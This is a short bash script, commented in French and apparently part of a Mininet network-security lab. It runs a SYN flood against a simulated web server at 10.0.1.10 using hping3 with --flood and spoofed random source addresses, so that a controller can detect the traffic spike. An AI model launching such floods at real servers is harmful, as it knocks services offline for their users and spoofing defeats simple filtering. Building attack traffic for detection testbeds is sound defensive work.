#!/bin/bash
# Attaque par déni de service vers le serveur web (sous-réseau 1).
#
# SYN flood avec hping3 : l'attaquant envoie un flot de paquets TCP SYN
# vers le port 80 du serveur, à une cadence élevée, en usurpant l'adresse
# source. Le serveur ouvre des demi-connexions qui saturent sa file. Le
# contrôleur verra un pic de paquets provenant d'un même port de switch.
#
# Tout reste dans le réseau simulé par Mininet.
#
# Usage (depuis la console Mininet) :
#     attaquant bash /app/attaques/dos.sh 15
set -e

CIBLE="10.0.1.10"     # serveur web
PORT=80
DUREE="${1:-15}"      # secondes

echo "SYN flood vers ${CIBLE}:${PORT} pendant ${DUREE} s"
# --flood : envoie aussi vite que possible, sans attendre de réponse
# --rand-source : usurpe l'IP source pour éviter un simple filtrage par IP
# -S : drapeau SYN. timeout coupe l'attaque après la durée voulue.
timeout "${DUREE}" hping3 -S --flood --rand-source -p "${PORT}" "${CIBLE}" \
    || true
echo "Attaque DoS terminée."
